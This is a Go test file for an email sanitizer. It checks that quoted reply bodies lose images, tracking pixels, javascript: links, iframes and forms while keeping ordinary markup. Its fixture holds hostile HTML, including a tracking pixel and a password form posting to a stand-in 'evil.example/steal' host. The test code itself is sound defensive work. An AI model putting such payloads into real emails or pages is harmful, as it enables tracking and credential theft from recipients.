package sanitize

import "testing"

// quotePayload is the adversarial original body a reply quote is built from: a
// tracking pixel, a cid: reference to a part the reply does not attach, a
// javascript: link, a CSS url() load, an iframe srcdoc and a credential form.
const quotePayload = `<p>Account notice</p>` +
	`<img src="https://evil.example/pixel.png" width="1" height="1">` +
	`<img src="cid:part1.abc@example.test" alt="inline">` +
	`<a href="javascript:alert(1)">verify</a>` +
	`<div style="background-image: url(https://evil.example/bg.png)">panel</div>` +
	`<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe>` +
	`<form action="https://evil.example/steal"><input name="password"></form>`

// TestPolicyKeepsARemoteImage pins the gap QuoteBody closes: the shared email
// policy allows absolute http(s) image sources, so sanitizing a quote with the
// policy alone would send the original's tracking pixel on to every recipient.
func TestPolicyKeepsARemoteImage(t *testing.T) {
	out := Policy().Sanitize(`<img src="https://evil.example/pixel.png">`)

	assertContains(t, out, `src="https://evil.example/pixel.png"`)
}

// TestQuoteBodyDropsEveryImage proves neither a remote pixel nor an unattached
// cid: reference survives into a quote: every <img> is gone, and no styling
// primitive that would load a picture is left behind.
func TestQuoteBodyDropsEveryImage(t *testing.T) {
	out := QuoteBody(quotePayload)

	assertNotContains(t, out, "<img", "pixel.png", "cid:", "url(", "background-image")
	assertContains(t, out, "<p>Account notice</p>", "<div>panel</div>")
}

// TestQuoteBodyStripsActiveMarkup proves the quote policy still does the
// policy's work: scripting, an iframe and a credential form are all removed.
func TestQuoteBodyStripsActiveMarkup(t *testing.T) {
	out := QuoteBody(quotePayload)

	assertNotContains(t, out, "javascript:", "<iframe", "srcdoc", "<form", "<input")
	assertContains(t, out, "<p>Account notice</p>")
}

// TestQuoteBodyIsTheEmailPolicyWithoutImages proves the quote policy carries
// the email policy's shape rather than a hand-rolled stricter policy: everyday
// mail markup and its inline styles survive, an image is the only thing lost.
func TestQuoteBodyIsTheEmailPolicyWithoutImages(t *testing.T) {
	const in = `<p>Hello <b>bold</b> and <em>italic</em></p>` +
		`<table width="600" cellpadding="0" cellspacing="0" border="0">` +
		`<tr><td style="color:#c00;font-weight:bold">cell</td></tr></table>` +
		`<p>Visit <a href="https://example.com/">example.com</a>.</p>` +
		`<img src="https://example.com/logo.png" alt="Logo" width="100" height="20">`

	out := QuoteBody(in)

	assertContains(t, out,
		"<p>Hello <b>bold</b> and <em>italic</em></p>",
		`style="color: #c00; font-weight: bold"`,
		`href="https://example.com/"`,
	)
	assertNotContains(t, out, "<img", "logo.png")
}
